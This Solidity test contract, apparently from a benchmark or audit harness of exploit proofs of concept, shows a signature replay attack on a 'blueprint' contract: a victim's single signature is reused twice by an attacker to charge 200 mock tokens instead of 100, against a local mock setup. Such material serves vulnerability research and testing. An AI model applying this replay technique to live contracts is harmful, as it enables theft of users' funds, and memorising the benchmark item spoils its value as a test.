// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_102_L08_r1 is ExhibitHarness {
    string constant SERVER_URL = "app.crestal.network";
    string constant PROPOSAL = "proposal";
    string constant CONFIG = "updated-config";

    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = projectId;
        bytes32 requestID = _createAgent(victim, pid);
        bytes memory sig = _sign(pk, pid);

        uint256 beforeBal = mockToken.balanceOf(victim);
        _replay(attacker, pid, requestID, sig);
        _replay(attacker, pid, requestID, sig);
        uint256 afterBal = mockToken.balanceOf(victim);

        assertEq(beforeBal - afterBal, 200e18, "signature replay did not charge twice");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createAgent(address victim, bytes32 pid) private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            pid, PROPOSAL, workerAddress, "server", address(mockToken)
        );
    }

    function _sign(uint256 pk, bytes32 pid) private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, CONFIG, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _replay(address attacker, bytes32 pid, bytes32 requestID, bytes memory sig) private {
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, CONFIG, sig
        );
    }
}
